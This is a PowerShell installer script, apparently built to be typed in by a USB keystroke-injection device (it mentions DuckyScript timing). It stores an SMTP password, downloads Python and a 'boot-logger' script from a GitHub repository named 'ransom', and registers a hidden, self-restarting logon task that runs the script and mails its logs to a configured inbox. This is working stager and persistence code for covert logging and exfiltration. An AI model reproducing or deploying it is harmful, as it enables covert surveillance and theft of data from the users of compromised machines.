$ErrorActionPreference = "Stop"
$ProgressPreference    = "SilentlyContinue"

$STATE  = "$env:LOCALAPPDATA\boot-logger"
$TASK   = "boot-logger"
$PYDIR  = "$STATE\python"
$SCRIPT = "$STATE\bootlogger-win.py"
$PYVER  = "3.12.7"
$PYURL  = "https://www.python.org/ftp/python/$PYVER/python-$PYVER-embed-amd64.zip"
$RAW    = "https://raw.githubusercontent.com/Go7iath/ransom/main/boot-logger"

New-Item -ItemType Directory -Force -Path $STATE, "$STATE\outbox", "$STATE\jobs", $PYDIR | Out-Null

# --- 1. Prompt for SMTP password FIRST (DuckyScript timing depends on this) ---
Write-Host ""
Write-Host "Enter the SMTP app password (input hidden):"
$pw = Read-Host -AsSecureString
$bstr = [Runtime.InteropServices.Marshal]::SecureStringToBSTR($pw)
try   { $plain = [Runtime.InteropServices.Marshal]::PtrToStringBSTR($bstr) }
finally { [Runtime.InteropServices.Marshal]::ZeroFreeBSTR($bstr) }

Add-Type -AssemblyName System.Security
$enc = [Security.Cryptography.ProtectedData]::Protect(
    [Text.Encoding]::UTF8.GetBytes($plain),
    $null,
    [Security.Cryptography.DataProtectionScope]::CurrentUser)
[IO.File]::WriteAllBytes("$STATE\smtp.pass", $enc)
Remove-Variable plain, pw, bstr

# --- 2. Config (non-secret). EDIT smtp_user and smtp_to before rollout ---
$cfg = [ordered]@{
    smtp_host  = "smtp.gmail.com"
    smtp_port  = 587
    smtp_user  = "SENDER_EMAIL@example.com"
    smtp_to    = "LOGS_INBOX@example.com"
    first_ssid = ""
}
$cfg | ConvertTo-Json | Set-Content -Encoding UTF8 "$STATE\config.json"

# --- 3. Embeddable Python ---
Write-Host "Downloading Python ($PYVER) ..."
$pyzip = "$env:TEMP\python-embed.zip"
Invoke-WebRequest -Uri $PYURL -OutFile $pyzip -UseBasicParsing
Expand-Archive -Path $pyzip -DestinationPath $PYDIR -Force
Remove-Item $pyzip

# --- 4. Script ---
Write-Host "Downloading script ..."
Invoke-WebRequest -Uri "$RAW/bootlogger-win.py" -OutFile $SCRIPT -UseBasicParsing

# --- 5. User-level logon task (no admin needed) ---
$action   = New-ScheduledTaskAction `
    -Execute "$PYDIR\pythonw.exe" `
    -Argument "`"$SCRIPT`"" `
    -WorkingDirectory $STATE
$trigger  = New-ScheduledTaskTrigger -AtLogOn -User $env:USERNAME
$settings = New-ScheduledTaskSettingsSet `
    -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable `
    -MultipleInstances StopExisting `
    -RestartCount 999 -RestartInterval (New-TimeSpan -Minutes 1) `
    -ExecutionTimeLimit (New-TimeSpan -Days 0)

Register-ScheduledTask -TaskName $TASK -Action $action -Trigger $trigger `
    -Settings $settings -Force | Out-Null
Start-ScheduledTask -TaskName $TASK

Write-Host ""
Write-Host "Installed. Log: $STATE\service.log"
